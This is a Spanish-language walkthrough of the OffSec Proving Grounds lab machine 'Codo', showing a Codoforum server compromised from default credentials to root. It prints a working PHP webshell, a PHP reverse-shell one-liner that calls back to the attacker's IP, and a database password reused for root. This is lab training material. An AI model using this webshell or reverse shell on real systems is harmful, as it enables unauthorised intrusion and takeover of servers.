---
icon: linux
---

# Codo

### Resumen

#### Detalles

| Campo                 | Detalle                |
| --------------------- | ---------------------- |
| **Nombre**            | Codo                   |
| **Sistema Operativo** | Linux                  |
| **Plataforma**        | OffSec Proving Grounds |
| **Fecha**             | 16/11/2026             |
| **IP Objetivo**       | 192.168.131.23         |

#### Executive Summary

La máquina **Codo** es un servidor web Linux que aloja el foro **Codoforum**, y permitió comprometer el sistema completo partiendo de unas credenciales por defecto. El punto de entrada fue el panel de administración del foro, accesible con `admin:admin`, desde el que se podía modificar la propia lista de extensiones permitidas en la subida de archivos.

Con esa restricción levantada, se subió una webshell en PHP a través del avatar del perfil de usuario, lo que dio ejecución de comandos como `www-data` y, mediante un one-liner de PHP, una reverse shell en el sistema. Ya dentro, el fichero de configuración `/var/www/html/sites/default/config.php` exponía en claro la contraseña de la base de datos del foro.

Esa misma contraseña estaba reutilizada en la cuenta de `root`, por lo que bastó un `su` desde una TTY interactiva para escalar a **root** sin necesidad de ningún exploit adicional.

**Impacto:** compromiso total del servidor, incluyendo acceso como root, debido al uso de credenciales por defecto en el panel de administración, a una restricción de subida de archivos que el propio panel permite desactivar y a la reutilización de la contraseña de la base de datos en la cuenta de root.

#### Técnicas

* Default Credentials (`admin:admin`)
* Unrestricted File Upload (Codoforum avatar, allowed upload types modified)
* Credential Disclosure (`config.php`)
* Credential Reuse

### Information Gathering

#### Port Scanning

##### TCP

Port discovering

```bash
> sudo nmap -sS -Pn -n -vv --min-rate 5000 -p- 192.168.131.23 -oG allPorts
```

| Puerto | Servicio |
| ------ | -------- |
| 80/tcp | http     |

#### Enumeration

##### Web

El servicio web del puerto 80 aloja un foro **Codoforum** de CODOLOGIC.

* El formulario de login del foro acepta las credenciales por defecto `admin:admin`.

<figure><img src="../../../.gitbook/assets/Perfil del usuario admin en Codoforum.png" alt="Perfil del usuario admin en Codoforum"><figcaption><p>Sesion iniciada en el foro como admin con las credenciales por defecto</p></figcaption></figure>

* Desde la pestaña Edit Account del perfil se permite subir una imagen para modificar el avatar.

<figure><img src="../../../.gitbook/assets/Formulario de edicion del perfil de admin con el campo Avatar.png" alt="Formulario de edicion del perfil de admin con el campo Avatar"><figcaption><p>La edicion del perfil permite subir una imagen como avatar</p></figcaption></figure>

* La edición del perfil era accesible cambiando el identificador numérico de la URL (`index.php?u=/user/profile/2/edit`), lo que daba acceso al perfil de otros usuarios (posible IDOR).

<figure><img src="../../../.gitbook/assets/Formulario de edicion del perfil del usuario anonymous.png" alt="Formulario de edicion del perfil del usuario anonymous"><figcaption><p>El identificador 2 de la URL carga el perfil del usuario anonymous</p></figcaption></figure>

* Se intentó subir directamente un archivo `.php` como avatar, pero la aplicación lo rechaza por la extensión.

<figure><img src="../../../.gitbook/assets/Mensaje de error File extension type not supported.png" alt="Mensaje de error File extension type not supported"><figcaption><p>La subida de un archivo .php se rechaza por extension</p></figcaption></figure>

Fuzzing de directorios

```bash
> ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -u http://192.168.131.23/FUZZ
```

**Directorios encontrados**:

* `/admin`
* `/sites`
* `/cache`
* `/sys`

En `/admin` hay un segundo formulario de login, que acepta también `admin:admin`.

**Resultado:** Se obtiene acceso al panel de administración del foro con credenciales por defecto, y se identifica la subida del avatar como el único punto de carga de archivos disponible.

### Explotación

#### Foothold

* **Vulnerabilidad:** Default Credentials (panel de administración de **Codoforum** accesible con `admin:admin`) + Unrestricted File Upload (la lista de extensiones permitidas es editable desde ese mismo panel)
* **Exploit:** webshell en PHP subida como avatar de perfil
* **Procedimiento:**

1. **Se accede al panel de administración**: Se entra en `/admin/index.php` con las credenciales por defecto `admin:admin`, las mismas del foro.

<figure><img src="../../../.gitbook/assets/Dashboard del panel de administracion CF - ACP.png" alt="Dashboard del panel de administracion CF - ACP"><figcaption><p>Panel de administracion de Codoforum con la sesion de admin iniciada</p></figcaption></figure>

Se obtuvo acceso al panel: `CF - ACP`

2. **Se añade la extensión `php` a los tipos de subida permitidos**: En `/admin/index.php?page=config` el campo `Allowed Upload types` controla qué extensiones acepta la aplicación, y es editable desde el propio panel. Se añade `php` a la lista.

<figure><img src="../../../.gitbook/assets/Campo Allowed Upload types en la configuracion del panel.png" alt="Campo Allowed Upload types en la configuracion del panel"><figcaption><p>El campo Allowed Upload types define las extensiones aceptadas en la subida</p></figcaption></figure>

3. **Se sube la webshell como avatar**: Desde la edición del perfil se vuelve a subir el archivo `.php`, que esta vez la aplicación acepta.

```php
<?php if(isset($_REQUEST["cmd"])){ echo "<pre>"; $cmd = ($_REQUEST["cmd"]); system($cmd); echo "</pre>"; die; }?>
```

El archivo se renombra a un hash y queda en `/sites/default/assets/img/profiles/`.

4. **Se comprueba la ejecución de comandos**: Se invoca la webshell pasando el comando por el parámetro `cmd`.

```
http://192.168.131.23/sites/default/assets/img/profiles/6afab80c98ed5.php?cmd=whoami
```

<figure><img src="../../../.gitbook/assets/Respuesta de la webshell mostrando www-data.png" alt="Respuesta de la webshell mostrando www-data"><figcaption><p>La webshell ejecuta comandos en el servidor</p></figcaption></figure>

Se obtuvo ejecución de comandos como el usuario: `www-data`

5. **Se obtiene una reverse shell**: Se deja un listener en la máquina atacante y se lanza un one-liner de PHP a través de la webshell.

```bash
# Máquina atacante
> rlwrap -Acr netcat -lvnp 9401
```

```bash
# Máquina víctima (a través de la webshell)
> php -r '$sock=fsockopen("192.168.45.201",9401);system("bash <&3 >&3 2>&3");'
```

<figure><img src="../../../.gitbook/assets/Listener de netcat recibiendo la conexion y salida del comando id.png" alt="Listener de netcat recibiendo la conexion y salida del comando id"><figcaption><p>La reverse shell se recibe como el usuario www-data</p></figcaption></figure>

Se obtuvo una shell como: `www-data`

* **Evidencia:** shell como `www-data` (captura del paso 5)

#### Privesc

* **Vulnerabilidades:** Credential Disclosure (contraseña de la base de datos en claro en `config.php`) > Credential Reuse (la misma contraseña está puesta en la cuenta de `root`)
* **Procedimiento:**

1. **Se revisa el archivo de configuración de Codoforum**: El archivo `/var/www/html/sites/default/config.php` guarda los parámetros de conexión a la base de datos.

```bash
> cat /var/www/html/sites/default/config.php
```

```php
<?php

/* 
 * @CODOLICENSE
 */

defined('IN_CODOF') or die();

$CF_installed=true;

function get_codo_db_conf() {


    $config = array (
  'driver' => 'mysql',
  'host' => 'localhost',
  'database' => 'codoforumdb',
  'username' => 'codo',
  'password' => 'FatPanda123',
  'prefix' => '',
  'charset' => 'utf8',
  'collation' => 'utf8_unicode_ci',
);

    return $config;
}

$DB = get_codo_db_conf();

$CONF = array (
    
  'driver' => 'Custom',
  'UID'    => '631042af544ef',
  'SECRET' => '631042af544f0',
  'PREFIX' => ''
);
```

_Credenciales obtenidas:_ `codo:FatPanda123`

2. **Se identifican los usuarios con shell**: Se filtra `/etc/passwd` para ver qué cuentas tienen shell interactiva y son candidatas a reutilización de credenciales.

```bash
> cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
offsec:x:1000:1000:,,,:/home/offsec:/bin/bash
```

Los usuarios con shell son `root` y `offsec`.

3. **Se prueba la contraseña de la base de datos con el usuario `root`**: Antes se mejora la shell a una TTY interactiva, ya que `su` no lee la contraseña desde una shell sin TTY.

```bash
www-data@codo:/var/www/html$ python3 -c "import pty;pty.spawn('/bin/bash')"
www-data@codo:/var/www/html$ su root
Password: FatPanda123
root@codo:/var/www/html# id
uid=0(root) gid=0(root) groups=0(root)
```

Se obtuvo acceso como: `root`

* **Evidencia:** (`proof.txt`)

<figure><img src="../../../.gitbook/assets/Contenido del archivo proof.txt leido como root.png" alt="Contenido del archivo proof.txt leido como root"><figcaption><p>Lectura de la flag proof.txt desde la cuenta de root</p></figcaption></figure>

#### Notes

* La IP objetivo durante la resolución fue `192.168.131.23` y la IP de la VPN del atacante `192.168.45.201`. Ambas cambian al reiniciar la máquina, así que hay que actualizar la del one-liner de la reverse shell.
* El avatar subido se renombra a un hash, por lo que hay que localizar el nombre resultante dentro de `/sites/default/assets/img/profiles/` antes de poder invocar la webshell.
* El comando `su` necesita una TTY, por eso la shell se mejora con `python3 -c "import pty;pty.spawn('/bin/bash')"` antes de intentar el cambio de usuario.
